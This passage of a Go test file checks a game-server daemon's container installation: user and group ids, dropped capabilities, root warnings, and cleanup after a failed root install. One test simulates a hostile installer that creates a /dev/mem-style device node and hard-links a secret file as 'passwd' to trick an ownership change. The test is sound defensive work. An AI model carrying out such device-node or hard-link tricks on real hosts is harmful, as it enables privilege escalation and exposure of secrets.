					Credential: &syscall.Credential{Uid: uint32(uid), Gid: uint32(gid)},
				}

				if out, err := write.CombinedOutput(); err != nil {
					t.Errorf("the user of the container cannot write the server directory: %v: %s", err, out)
				}
			}

			_, err, out := stand.install(t, context.Background(), newEngine)
			require.NoError(t, err, out)
			assert.Equal(t, uid, ownerOf(t, stand.path("server.jar")))

			require.NoError(t, os.RemoveAll(stand.serverDir), "a reinstall removes the server directory first")

			_, err, out = stand.install(t, context.Background(), newEngine)
			require.NoError(t, err, out)
			assert.Equal(t, uid, ownerOf(t, stand.path("server.jar")))
			assert.Zero(t, ownerOf(t, servers), "only the server directory itself is handed over")

			seen := stand.engine.seen()
			require.NotNil(t, seen.created)
			assert.Equal(t, fmt.Sprintf("%d:%d", uid, gid), seen.created.user)
			assert.Equal(t, []string{"ALL"}, seen.created.capDrop)
			assert.True(t, seen.created.noNewPrivileges)
			assert.NotContains(t, out, "runs as root")

			require.NotNil(t, seen.archive)
			require.Len(t, seen.archive.files, 1)
			assert.Equal(t, uid, seen.archive.files[0].uid)
			assert.Equal(t, gid, seen.archive.files[0].gid)
		})
	}
}

// A server without a user runs as root where the daemon does, its game
// server container and its installation container alike. That is warned
// about, and held to the layout a root container is.
func TestContainerInstallAsRoot_ServerWithoutAUser(t *testing.T) {
	t.Parallel()
	requireRoot(t)

	for engineName, newEngine := range containerEngines {
		t.Run(engineName, func(t *testing.T) {
			t.Parallel()

			stand := givenContainerInstallStand(t, "", nil)

			_, err, out := stand.install(t, context.Background(), newEngine)

			require.NoError(t, err, out)
			assert.Contains(t, out, "Warning: the installation container runs as root (0:0)")

			created := stand.engine.seen().created
			require.NotNil(t, created)
			assert.Equal(t, "0:0", created.user)
			assert.Equal(t, []string{"CAP_MKNOD", "CAP_SETFCAP"}, created.capDrop)

			stand = givenContainerInstallStand(t, "", nil)
			require.NoError(t, os.Chown(filepath.Join(stand.cfg.WorkPath, "servers"), tenantUID, tenantGID))

			_, err, out = stand.install(t, context.Background(), newEngine)

			require.Error(t, err, out)
			assert.Contains(t, err.Error(), "or once the game server has a user other than root")
		})
	}
}

// A failed installation by a root container leaves no device node behind, and
// a file of the node linked into the server directory keeps its owner.
func TestContainerInstallAsRoot_SweepsAfterAFailedRun(t *testing.T) {
	t.Parallel()
	requireRoot(t)
	requireGameap(t)

	for engineName, newEngine := range containerEngines {
		t.Run(engineName, func(t *testing.T) {
			t.Parallel()

			stand := givenContainerInstallStand(t, "gameap", map[string]string{keyDockerInstallationUser: "root"})
			stand.engine.exitCode = 2
			stand.engine.onStart = func() {
				require.NoError(t, unix.Mknod(stand.path("mem"), unix.S_IFCHR|0o666, int(unix.Mkdev(1, 1))))
				require.NoError(t, os.Link(stand.secret, stand.path("passwd")))
			}

			_, err, out := stand.install(t, context.Background(), newEngine)

			require.Error(t, err, out)
			assert.Contains(t, err.Error(), "exit code 2")

			_, err = os.Lstat(stand.path("mem"))
			require.ErrorIs(t, err, os.ErrNotExist)
			assert.Contains(t, out, "Removed device nodes 1 entries: mem")

			assert.Zero(t, ownerOf(t, stand.secret), "a file of the node keeps its owner")
			assert.Contains(t, out, "Left their owner to files that have more names, possibly outside the tree, 1 entries: passwd")
		})
	}
}

// openPathTo lets every user reach path: t.TempDir closes the directories it
// makes to everyone but root, as a work directory is not.
func openPathTo(t *testing.T, path string) {
	t.Helper()

	tmp := filepath.Clean(os.TempDir()) + string(filepath.Separator)

	for dir := filepath.Dir(path); strings.HasPrefix(dir, tmp); dir = filepath.Dir(dir) {
		require.NoError(t, os.Chmod(dir, 0o755))
	}
}

// requireGameap returns the ids of gameap, the game server user of the root
// tests, and skips the test where there is no such user.
func requireGameap(t *testing.T) (uid, gid int) {
	t.Helper()

	found, err := user.Lookup("gameap")
	if err != nil {
		t.Skipf("the user gameap is not there: %v", err)
	}

	uid, err = strconv.Atoi(found.Uid)
	require.NoError(t, err)
	gid, err = strconv.Atoi(found.Gid)
	require.NoError(t, err)

	return uid, gid
}
